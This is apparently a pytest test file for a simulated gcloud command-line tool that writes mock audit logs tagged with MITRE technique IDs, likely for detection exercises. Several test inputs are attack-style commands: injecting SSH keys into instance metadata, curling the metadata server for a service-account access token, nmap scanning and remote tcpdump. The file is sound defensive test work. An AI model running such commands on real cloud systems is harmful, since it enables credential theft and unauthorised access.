        run("gcloud compute instances add-metadata vm --metadata=ssh-keys=x")
        out = run(['gcloud', 'logging', 'read', 'protoPayload.methodName="v1.compute.instances.setMetadata"',
                   '--format=value(protoPayload.methodName)'])[1]
        assert out.strip() == "v1.compute.instances.setMetadata"
        everything = json.loads(run("gcloud logging read severity>=INFO --format=json --limit=1")[1])
        assert len(everything) == 1
        assert run(['gcloud', 'logging', 'read', 'protoPayload.methodName:"NoSuchMethod"'])[1] == ""
        monkeypatch.setenv("MITRE_TECHNIQUE", "T0000")
        assert run(['gcloud', 'logging', 'read', 'protoPayload.methodName="v1.compute.instances.insert"'])[1] == ""

    def test_logging_read_includes_denied_events_and_skips_garbage(self, run, tmp_path):
        run("gcloud compute instances describe gone")
        run("gcloud compute instances delete gone")
        run("gcloud compute instances stop gone")
        with open(tmp_path / "audit.json", "a") as fh:
            fh.write("not-json\n")
        entries = json.loads(run("gcloud logging read x --format=json")[1])
        assert entries[0]["protoPayload"]["status"]["code"] == 7

    def test_logging_read_without_audit_log(self, monkeypatch):
        monkeypatch.delenv("AUDIT_LOG_FILE", raising=False)
        assert gs.Simulator().run("gcloud", ["logging", "read", "x"])[1] == ""

    def test_curl(self, run):
        assert run("curl -s -w %{http_code} -o /dev/null https://compute.googleapis.com/compute/v1/projects/p/zones")[1].strip() == "200"
        assert "access_token" in run("curl -H Metadata-Flavor:Google http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token")[1]
        assert "compute@developer" in run("curl http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/email")[1]
        assert run("curl http://metadata.google.internal/computeMetadata/v1/project/project-id")[1].strip() == "simulated-metadata-value"
        assert "storage#buckets" in run("curl https://storage.googleapis.com/storage/v1/b?project=p")[1]
        assert json.loads(run("curl https://example.com")[1])["kind"] == "simulated#response"

    def test_bq_rows_round_trip(self, run):
        run(["bq", "query", "INSERT INTO `p.d.t` (id, s) VALUES (1, 'CONFIDENTIAL')"])
        assert "CONFIDENTIAL" in run(["bq", "query", "SELECT * FROM `p.d.t`"])[1]
        assert run(["bq", "mk", "--dataset", "p:d"])[1] == ""

    def test_other_tools_are_inert(self, run):
        assert run("ssh -i key user@203.0.113.10 true") == (0, "", "")
        assert run("nmap -Pn 10.0.0.1")[0] == 0


# ---------------------------------------------------------------------------
# CLI entry point
# ---------------------------------------------------------------------------

class TestMain:
    def test_usage(self, capsys):
        assert gs.main([]) == 2
        assert "usage" in capsys.readouterr().err

    def test_banner_and_output(self, sim_factory, capsys, monkeypatch):
        monkeypatch.delenv("SIM_QUIET", raising=False)
        assert gs.main(["gcloud", "config", "get-value", "project"]) == 0
        cap = capsys.readouterr()
        assert cap.out == "mitre-secure\n" and "[MOCK gcloud]" in cap.err

    def test_quiet_and_error_exit(self, sim_factory, capsys, monkeypatch):
        monkeypatch.setenv("SIM_QUIET", "true")
        assert gs.main(["gcloud", "org-policies", "describe", "nope"]) == 1
        cap = capsys.readouterr()
        assert cap.out == "" and "NOT_FOUND" in cap.err and "[MOCK" not in cap.err

    def test_helpers(self):
        assert gs._split_metadata("a=1,b=x,y,c=3") == ["a=1", "b=x,y", "c=3"]
        assert gs._meta_get([{"key": "k", "value": "v"}], "k") == "v"
        assert gs._meta_get([], "k") is None
        assert gs._bucket("gs://b/x/y") == "b"
        assert gs._object_key(Path("f.txt"), Path("f.txt"), "gs://b/dir/") == "gs://b/dir/f.txt"
        assert gs._object_key(Path("f.txt"), Path("f.txt"), "gs://b/name") == "gs://b/name"


# ---------------------------------------------------------------------------
# Cloud Monitoring alert policies and LogEntry rendering
# ---------------------------------------------------------------------------

class TestMonitoringPolicies:
    def test_create_list_update_describe_delete(self, run, tmp_path):
        src = tmp_path / "p.json"
        src.write_text(json.dumps({"displayName": "x", "userLabels": {"mitre_technique": "mitre_t1"}}))
        rc, out, _ = run(f"gcloud alpha monitoring policies create --policy-from-file={src} --format=value(name)")
        assert rc == 0 and out.strip() == "projects/mitre-secure/alertPolicies/1001"
        src2 = tmp_path / "q.json"
        src2.write_text(json.dumps({"displayName": "y", "userLabels": {"mitre_technique": "mitre_t2"}}))
        assert run(f"gcloud alpha monitoring policies create --policy-from-file={src2}")[0:2] == (0, "")
        rc, out, _ = run('gcloud alpha monitoring policies list --filter=userLabels.mitre_technique="mitre_t2"')
        assert out.strip() == "projects/mitre-secure/alertPolicies/1002"
        rc, out, _ = run("gcloud alpha monitoring policies list")
        assert len(out.split()) == 2
        src2.write_text(json.dumps({"displayName": "z", "userLabels": {"mitre_technique": "mitre_t2"}}))
        assert run(f"gcloud alpha monitoring policies update projects/mitre-secure/alertPolicies/1002 "
                   f"--policy-from-file={src2}")[0] == 0
        rc, out, _ = run("gcloud alpha monitoring policies describe projects/mitre-secure/alertPolicies/1002 "
                         "--format=value(displayName)")
        assert out.strip() == "z"
        assert run("gcloud alpha monitoring policies delete projects/mitre-secure/alertPolicies/1002")[0] == 0
        rc, _, err = run("gcloud alpha monitoring policies describe projects/mitre-secure/alertPolicies/1002")
        assert rc != 0 and "NOT_FOUND" in err
        assert [e["method"] for e in audit(tmp_path)][-1] == "gcloud.monitoring.policies.describe"

    def test_create_needs_a_valid_policy_file(self, run, tmp_path):
        rc, _, err = run("gcloud alpha monitoring policies create")
        assert rc == 2 and "--policy-from-file is required" in err
        bad = tmp_path / "bad.json"
        bad.write_text("{not json")
        rc, _, err = run(f"gcloud alpha monitoring policies create --policy-from-file={bad}")
        assert rc == 1 and "invalid policy file" in err
        rc, _, err = run(f"gcloud alpha monitoring policies create --policy-from-file={tmp_path / 'none.json'}")
        assert rc == 1 and "invalid policy file" in err


def test_to_log_entry():
    ok = gs.to_log_entry({"timestamp": "t", "method": "m", "project": "p", "resource": "r",
                          "principal": "a@example.com", "status": "SUCCESS (SIMULATED)"})
    assert ok == {"timestamp": "t", "logName": "projects/p/logs/cloudaudit.googleapis.com%2Factivity",
                  "protoPayload": {"methodName": "m", "resourceName": "r",
                                   "authenticationInfo": {"principalEmail": "a@example.com"}, "status": {}}}
    denied = gs.to_log_entry({"method": "m", "command": "compute instances delete vm-1",
                              "status": "DENIED (SIMULATED): no"}, log_id="x", default_project="d")
    assert denied["logName"] == "projects/d/logs/x"
    assert denied["protoPayload"]["resourceName"] == "vm-1"
    assert denied["protoPayload"]["status"] == {"code": 7, "message": "DENIED (SIMULATED): no"}


class TestGuestExec:
    def test_compute_ssh_command_records_a_guest_execution(self, run, tmp_path):
        rc, _, _ = run(["gcloud", "compute", "ssh", "me@vm-1", "--zone=us-east1-b", "--project=p1",
                        '--command=sudo tcpdump -i any -c "10"'])
        assert rc == 0
        api, guest = audit(tmp_path)[-2:]
        assert api["method"] == "v1.compute.instances.get"
        assert guest["tool"] == "guest" and guest["method"] == gs.GUEST_EXEC_METHOD
        assert guest["command"] == 'sudo tcpdump -i any -c "10"'
        assert guest["resource"] == "projects/p1/zones/us-east1-b/instances/vm-1"
        assert guest["technique"] == "T9999"
        entry = gs.to_log_entry(guest)
        assert entry["logName"] == "projects/p1/logs/auditd"
        assert entry["resource"] == {"type": "gce_instance", "labels": {"instance_id": "vm-1"}}
        assert entry["textPayload"] == "type=EXECVE msg=audit(0.000:1): proctitle=\"sudo tcpdump -i any -c '10'\""

    def test_default_zone_and_project(self, run, tmp_path):
        assert run("gcloud compute ssh vm-2 --command whoami")[0] == 0
        assert audit(tmp_path)[-1]["resource"] == "projects/mitre-secure/zones/us-central1-a/instances/vm-2"

    @pytest.mark.parametrize("cmdline", [
        "gcloud compute ssh vm-1",                      # interactive session: no command
        "gcloud compute instances list --command=x",    # not ssh
    ])
    def test_no_guest_execution_without_a_remote_command(self, run, tmp_path, cmdline):
        assert run(cmdline)[0] == 0
        assert all(e["tool"] != "guest" for e in audit(tmp_path))
